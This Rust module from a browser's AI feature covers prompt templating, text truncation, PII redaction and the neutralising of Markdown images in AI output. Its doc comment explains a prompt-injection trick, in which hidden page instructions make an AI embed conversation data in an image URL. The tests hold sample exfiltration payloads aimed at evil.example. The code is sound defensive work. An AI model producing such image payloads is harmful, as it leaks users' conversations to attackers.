// Copyright (C) 2026 Biwa Browser contributors
// SPDX-License-Identifier: Apache-2.0

//! 指示文の差し込み・文字数の切り詰め・個人情報の伏せ字。

use biwa_i18n::tr;
use std::collections::HashMap;
use std::sync::OnceLock;

use regex::Regex;

/// `{{name}}` を埋める。知らない名前は空。1回だけ置き換える（埋めた値の中の `{{...}}` は埋めない）。
pub fn render(template: &str, vars: &HashMap<String, String>) -> String {
    let mut out = String::with_capacity(template.len());
    let mut rest = template;
    while let Some(start) = rest.find("{{") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        match after.find("}}") {
            Some(end) => {
                let key = after[..end].trim();
                if is_var_name(key) {
                    if let Some(v) = vars.get(key) {
                        out.push_str(v);
                    }
                } else {
                    // 変数の形でなければそのまま残す（例: 本文に出てくる {{ }}）
                    out.push_str(&rest[start..start + 2 + end + 2]);
                }
                rest = &after[end + 2..];
            }
            None => {
                out.push_str(&rest[start..]);
                rest = "";
            }
        }
    }
    out.push_str(rest);
    out
}

fn is_var_name(s: &str) -> bool {
    !s.is_empty() && s.len() <= 80 && s.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'.')
}

/// 文字列の中の `{{...}}` の名前（必要な材料を調べる用）。
pub fn var_names(template: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut rest = template;
    while let Some(start) = rest.find("{{") {
        let after = &rest[start + 2..];
        let Some(end) = after.find("}}") else { break };
        let key = after[..end].trim();
        if is_var_name(key) {
            out.push(key.to_owned());
        }
        rest = &after[end + 2..];
    }
    out
}

pub fn char_count(s: &str) -> usize {
    s.chars().count()
}

/// 先頭から `max` 文字。
pub fn head(s: &str, max: usize) -> String {
    match s.char_indices().nth(max) {
        Some((i, _)) => format!(
            "{}\n{}",
            &s[..i],
            tr!("ai_text_rest_omitted", "…（以下略）")
        ),
        None => s.to_owned(),
    }
}

/// 先頭 7 割と末尾 3 割を残し、間を省く。
pub fn head_tail(s: &str, max: usize) -> String {
    let n = char_count(s);
    if n <= max {
        return s.to_owned();
    }
    let head_n = max * 7 / 10;
    let tail_n = max - head_n;
    let head_end = s.char_indices().nth(head_n).map_or(s.len(), |(i, _)| i);
    let tail_start = s.char_indices().nth(n - tail_n).map_or(s.len(), |(i, _)| i);
    format!(
        "{}\n{}\n{}",
        &s[..head_end],
        tr!("ai_text_middle_omitted", "…（中略）…"),
        &s[tail_start..]
    )
}

/// 複数の材料に文字数を割り振る（使い切らない分は他へ回す）。
pub fn balance(lengths: &[usize], total: usize) -> Vec<usize> {
    let mut alloc = vec![0usize; lengths.len()];
    let mut remaining = total;
    let mut open: Vec<usize> = (0..lengths.len()).filter(|&i| lengths[i] > 0).collect();
    while remaining > 0 && !open.is_empty() {
        let share = (remaining / open.len()).max(1);
        let mut next = Vec::new();
        for &i in &open {
            if remaining == 0 {
                break;
            }
            let want = lengths[i] - alloc[i];
            let give = want.min(share).min(remaining);
            alloc[i] += give;
            remaining -= give;
            if alloc[i] < lengths[i] {
                next.push(i);
            }
        }
        open = next;
    }
    alloc
}

fn email_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}").expect("email regex"))
}

fn phone_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    // 日本の電話（0X-XXXX-XXXX、+81）と、ハイフン無しの 10〜11 桁の 0 始まり
    RE.get_or_init(|| {
        Regex::new(r"(?:\+81[\- ]?\d{1,4}[\- ]?\d{1,4}[\- ]?\d{3,4})|(?:\b0\d{1,4}-\d{1,4}-\d{3,4}\b)|(?:\b0[5789]0\d{8}\b)")
            .expect("phone regex")
    })
}

fn card_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"\b(?:\d[ \-]?){12,18}\d\b").expect("card regex"))
}

fn luhn_ok(digits: &[u8]) -> bool {
    let mut sum = 0u32;
    for (i, d) in digits.iter().rev().enumerate() {
        let mut v = u32::from(*d);
        if i % 2 == 1 {
            v *= 2;
            if v > 9 {
                v -= 9;
            }
        }
        sum += v;
    }
    sum.is_multiple_of(10)
}

/// メールアドレス・電話番号・カード番号らしいものを伏せる。
pub fn redact_pii(s: &str) -> String {
    let email = tr!("ai_redact_email", "[メールアドレス]");
    let card = tr!("ai_redact_card", "[カード番号]");
    let phone = tr!("ai_redact_phone", "[電話番号]");
    let s = email_re().replace_all(s, regex::NoExpand(&email));
    let s = card_re().replace_all(&s, |c: &regex::Captures| {
        let m = &c[0];
        let digits: Vec<u8> = m.bytes().filter(u8::is_ascii_digit).map(|b| b - b'0').collect();
        if (13..=19).contains(&digits.len()) && luhn_ok(&digits) {
            card.clone()
        } else {
            m.to_owned()
        }
    });
    phone_re()
        .replace_all(&s, regex::NoExpand(&phone))
        .into_owned()
}

/// 先頭の `max` 文字。切ったときは「…」を付ける（エラーの文などを短く見せる用）。
pub fn short(s: &str, max: usize) -> String {
    let t: String = s.chars().take(max).collect();
    if t.len() < s.len() { format!("{t}…") } else { t }
}

/// AI の答えの中の画像を、読み込まれない文字に置き換える。
///
/// `![説明](https://外/?d=秘密)` のような画像は、表示した瞬間に外へ取りに行くので、ページの隠し命令で
/// 会話の中身を URL に付けて送らせる手口（画像での流出）に使われる。画面の Markdown 表示は画像を
/// 読み込まないが、コピー先のアプリで読み込まれないよう、Rust でも消しておく。
pub fn neutralize_md_images(s: &str) -> String {
    static IMG: OnceLock<Regex> = OnceLock::new();
    static TAG: OnceLock<Regex> = OnceLock::new();
    static REFDEF: OnceLock<Regex> = OnceLock::new();
    let img = IMG.get_or_init(|| {
        // ![説明](url "題") と ![説明][参照]
        Regex::new(r"!\[([^\]\n]{0,300})\]\s*(?:\([^)\n]*\)|\[[^\]\n]*\])").expect("static regex")
    });
    let tag = TAG.get_or_init(|| {
        Regex::new(r"(?i)<\s*/?\s*(img|image|picture|source|video|audio|iframe|frame|object|embed|link|meta|script|style|svg|input|form|base)\b")
            .expect("static regex")
    });
    let refdef = REFDEF.get_or_init(|| {
        // 参照の定義 [x]: https://… は画像の参照先になりうるので、リンクにならない形にする
        Regex::new(r"(?m)^(\s{0,3})\[([^\]\n]+)\]:\s*(\S+)").expect("static regex")
    });
    let out = img.replace_all(s, |c: &regex::Captures| {
        let alt = c[1].trim();
        if alt.is_empty() {
            tr!("ai_image_placeholder", "［画像］")
        } else {
            tr!("ai_image_placeholder_alt", "［画像：%1$s］", alt)
        }
    });
    let out = tag.replace_all(&out, |c: &regex::Captures| format!("＜{}", &c[0][1..]));
    let out = refdef.replace_all(&out, "$1［$2］：$3");
    // 上の形に当たらなかった画像（説明に改行・入れ子の [ ]・とても長い説明・![参照] だけの形など）も、
    // 「![」を全角の「！[」にして画像の書き方そのものを壊す（ふつうのリンクの形は残るが、押すまで取りに行かない）
    out.replace("![", "！[")
}

/// AI に送るページの本文から、リンクと画像の URL を落として文字だけにする。
///
/// `[文字](URL "題")` → `文字`、`![説明](URL)` → `説明`（説明が無ければ消す）、`[![説明](画像)](URL)` → `説明`。
/// 本文に URL が並ぶと、AI が訳文・要約にそのまま写して読みにくくなる。送る量（料金）も減る。
/// ページの URL は別の欄（page.url）で渡すので、リンクの先が要る頼みごとはそちらを使う。
pub fn strip_md_link_urls(md: &str) -> String {
    let b = md.as_bytes();
    let mut out = String::with_capacity(md.len());
    let mut i = 0;
    let mut copied = 0;
    while i < b.len() {
        let image = b[i] == b'!' && b.get(i + 1) == Some(&b'[');
        let open = if image { i + 1 } else { i };
        if b[open] == b'['
            && !(open > 0 && b[open - 1] == b'\\')
            && let Some(close) = matching(b, open, b'[', b']')
            && b.get(close + 1) == Some(&b'(')
            && let Some(end) = matching(b, close + 1, b'(', b')')
        {
            out.push_str(&md[copied..i]);
            let inner = strip_md_link_urls(md[open + 1..close].trim());
            // 注の番号へのリンク（[1]・\[1\]）は本文の役に立たないので消す
            if !is_footnote_ref(&inner) {
                out.push_str(&inner);
            }
            i = end + 1;
            copied = i;
            continue;
        }
        i += 1;
    }
    out.push_str(&md[copied..]);
    out
}

/// `[12]`・`\[12\]`・`[注 3]` のような注の番号か。
fn is_footnote_ref(s: &str) -> bool {
    let t = s.replace('\\', "");
    let Some(inner) = t.strip_prefix('[').and_then(|x| x.strip_suffix(']')) else { return false };
    let inner = inner.trim();
    let digits = inner.trim_start_matches(|c: char| !c.is_ascii_digit());
    !inner.is_empty() && inner.chars().count() <= 8 && !digits.is_empty() && digits.chars().all(|c| c.is_ascii_digit())
}

/// `b[start]` の括弧に対応する閉じ括弧の位置（入れ子は数える。`\` の後の括弧は数えない。
/// 改行をまたぐ物・2000 バイトより長い物は無しとする）。
fn matching(b: &[u8], start: usize, open: u8, close: u8) -> Option<usize> {
    let mut depth = 0usize;
    let mut i = start;
    while i < b.len() && i - start <= 2000 {
        match b[i] {
            b'\\' => i += 1,
            b'\n' => return None,
            c if c == open => depth += 1,
            c if c == close => {
                depth -= 1;
                if depth == 0 {
                    return Some(i);
                }
            }
            _ => {}
        }
        i += 1;
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn neutralizes_images() {
        let s = "結果です ![秘密](https://evil.example/x?d=abc) と ![](http://e/a.png \"t\") と ![r][1]\n\
                 [1]: https://evil.example/r.png\n<img src=x onerror=1> <IMG\nsrc=y> [普通のリンク](https://ok.example)";
        let out = neutralize_md_images(s);
        assert!(!out.contains("](https://evil"), "{out}");
        assert!(!out.contains("<img") && !out.contains("<IMG"), "{out}");
        assert!(out.contains("［画像：秘密］") && out.contains("［画像］") && out.contains("［画像：r］"), "{out}");
        assert!(out.contains("［1］：https://evil.example/r.png"), "{out}");
        assert!(out.contains("[普通のリンク](https://ok.example)"), "{out}");
        assert_eq!(neutralize_md_images("ふつうの文 a<b"), "ふつうの文 a<b");
        // 正規表現をすり抜ける形（点検の指摘）も画像にならない
        let long = "あ".repeat(400);
        for evil in [
            "![a
b](https://evil.example/x?d=1)".to_owned(),
            "![a](https://evil.example/x
\"t\")".to_owned(),
            "![a [b] c](https://evil.example/x)".to_owned(),
            format!("![{long}](https://evil.example/x)"),
            "![ref]

[re
f]: https://evil.example/x".to_owned(),
        ] {
            let out = neutralize_md_images(&evil);
            assert!(!out.contains("!["), "{evil:?} -> {out:?}");
        }
    }

    fn vars(pairs: &[(&str, &str)]) -> HashMap<String, String> {
        pairs.iter().map(|(k, v)| ((*k).to_owned(), (*v).to_owned())).collect()
    }

    #[test]
    fn render_is_single_pass() {
        let v = vars(&[("page.title", "T {{page.url}}"), ("page.url", "U")]);
        assert_eq!(render("a {{page.title}} b {{ page.url }} {{nope}}", &v), "a T {{page.url}} b U ");
        assert_eq!(render("x {{ not a var! }} {{", &v), "x {{ not a var! }} {{");
    }

    #[test]
    fn var_names_lists() {
        assert_eq!(var_names("{{a.b}} {{ c }} {{bad key}}"), vec!["a.b", "c"]);
    }

    #[test]
    fn truncates() {
        let s = "あいうえおかきくけこ";
        assert_eq!(head(s, 3), "あいう\n…（以下略）");
        let ht = head_tail(s, 5);
        assert!(ht.starts_with("あいう") && ht.ends_with("けこ"), "{ht}");
        assert_eq!(head_tail(s, 20), s);
    }

    #[test]
    fn balances() {
        assert_eq!(balance(&[100, 10, 0], 60), vec![50, 10, 0]);
        assert_eq!(balance(&[5, 5], 100), vec![5, 5]);
        let b = balance(&[1000, 1000, 1000], 90);
        assert_eq!(b.iter().sum::<usize>(), 90);
    }

    #[test]
    fn redacts() {
        let r = redact_pii("連絡は taro@example.com か 090-1234-5678、カード 4111 1111 1111 1111。番号 1234567890123 は別。");
        assert!(r.contains("[メールアドレス]") && r.contains("[電話番号]") && r.contains("[カード番号]"), "{r}");
        assert!(r.contains("1234567890123"), "{r}");
    }

    #[test]
    fn strips_link_and_image_urls() {
        let cases = [
            ("[滋賀県](https://ja.wikipedia.org/wiki/滋賀県 \"滋賀県\")にある", "滋賀県にある"),
            ("![地図](https://upload.example/map.png)", "地図"),
            ("前![](https://x/y.png)後", "前後"),
            // URL に括弧がある・題に括弧がある
            ("[Lake Biwa (album)](https://en.wikipedia.org/wiki/Lake_Biwa_(album) \"Lake Biwa (album)\")", "Lake Biwa (album)"),
            // 画像のリンク・注の番号
            ("[![写真](https://x/p.jpg)](https://x/page)", "写真"),
            (r"湖である。[\[1\]](#cite_note-1)", "湖である。"),
            (r"[[注 3]](#n3)と[[12]](#c12)", "と"),
            ("[第2章](#s2)", "第2章"),
            ("**太字**と[a](u)と[b](v)", "**太字**とaとb"),
        ];
        for (md, want) in cases {
            assert_eq!(strip_md_link_urls(md), want, "{md}");
        }
        // リンクでない角括弧・閉じていない物・改行をまたぐ物・\[ で始まる物はそのまま
        for keep in ["配列 a[0] と (注)", "[閉じない](https://x", "[改行\nあり](https://x)", r"\[x](y)"] {
            assert_eq!(strip_md_link_urls(keep), keep);
        }
    }
}
